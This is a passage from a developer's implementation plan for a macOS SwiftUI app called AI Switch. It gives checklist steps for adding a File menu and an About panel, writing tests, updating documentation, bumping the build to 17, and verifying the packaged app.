- [ ] **Step 1: Spike the File menu position (throwaway, not committed)**

Try `CommandGroup(replacing: .newItem) { … }` with the four items. Build with `./build.sh --no-install`, open the packaged app, and read the menu bar order:
```bash
osascript -e 'tell application "System Events" to tell process "AISwitch" to get name of menu bar items of menu bar 1'
```
Expected: `Apple, AI Switch, File, Edit, View, Window, Help`. If File is missing or after View, try `CommandGroup(replacing: .saveItem)`; if neither works, insert an `NSMenuItem` titled "File" at index 1 of `NSApp.mainMenu` in `applicationDidFinishLaunching` and re-check after switching sections (SwiftUI may rebuild the menu). Record which worked in the commit message.

- [ ] **Step 2: Write failing tests**

```swift
func testSaveHarnessReportNeedsACheck()     // harness nil → "No check has run yet."; with result → nil
func testAboutCreditsCopy()                 // credits(licencesURL: nil).string == AboutPanel.summary; with URL contains "Licences" with .link attribute
func testHarnessReportTextExcludesInstructions()
```

- [ ] **Step 3: Implement**

File menu items, in order: "Save Harness Report…", "Preview Diagnostic Export…", divider, "Save Conversation…", "Import Model Folder…". Each calls `model.openWorkspace?()` first, then the existing action (`saveHarnessReport`, `previewExport`, `saveTranscript`, `importModel`), with `.disabled(because:)` from `saveHarnessReportDisabledReason`, none, `saveConversationDisabledReason`, `modelSelectionDisabledReason`. No new key equivalents. About: `CommandGroup(replacing: .appInfo) { Button("About AI Switch") { AboutPanel.show() } }`.

- [ ] **Step 4: Run and verify**

Run: `swift test --build-system swiftbuild` → PASS. Rebuild the package; check menu bar order (command above), each File item's enabled state before and after a harness check, and the About panel showing "Version 0.7.0 (17)" after Task 9's bump (until then 16), the summary and a working Licences link.

- [ ] **Step 5: Commit** — `git commit -m "Add a File menu and an About panel with credits and licences"`

### Task 9: Documentation, build 17, final verification

**Files:**
- Modify: `build.sh:57` (`<string>17</string>`)
- Modify: `docs/DESIGN.md` (§ Harnesses: switch, map, symbols, list; § Keyboard and Accessibility: File menu)
- Modify: `CLAUDE.md`, `AGENTS.md` (Harness/ file list: `InstalledPlugins`, `PluginEnablement`, `HarnessActivation`, `HarnessFlow`; the three new reads in "Rules that are easy to violate"; test suite list adds `PluginEnablementTests`, `HarnessActivationTests`, `HarnessFlowTests`)
- Modify: `docs/IMPLEMENTATION_PLAN.md`, `CHANGELOG.md`
- Modify: `docs/superpowers/specs/2026-11-23-harness-flow-map-design.md` (Status: built on *date*)

- [ ] **Step 1: Update docs and the build number** as listed. Keep CLAUDE.md and AGENTS.md facts identical where shared.

- [ ] **Step 2: Full verification**

```bash
swift test --build-system swiftbuild
./build.sh --no-install
plutil -extract CFBundleVersion raw "build/AI Switch.app/Contents/Info.plist"   # 17
```
Expected: all tests pass; packaging verifies; `17`.

- [ ] **Step 3: Packaged-app checks** (owner present for anything OS-visible; nothing is installed to `~/Applications`)

Menu bar order; File items and disabled reasons; About; Harnesses both panes at 1060 and 840 wide, light and dark; keyboard traversal of nodes and List; VoiceOver reading one node and one List row (record as not established if the owner skips it). Record results in `docs/VALIDATION.md` as a new dated entry, stating plainly what was not checked.

- [ ] **Step 4: Commit** — `git commit -m "Document the harness flow map and make it build 17"`
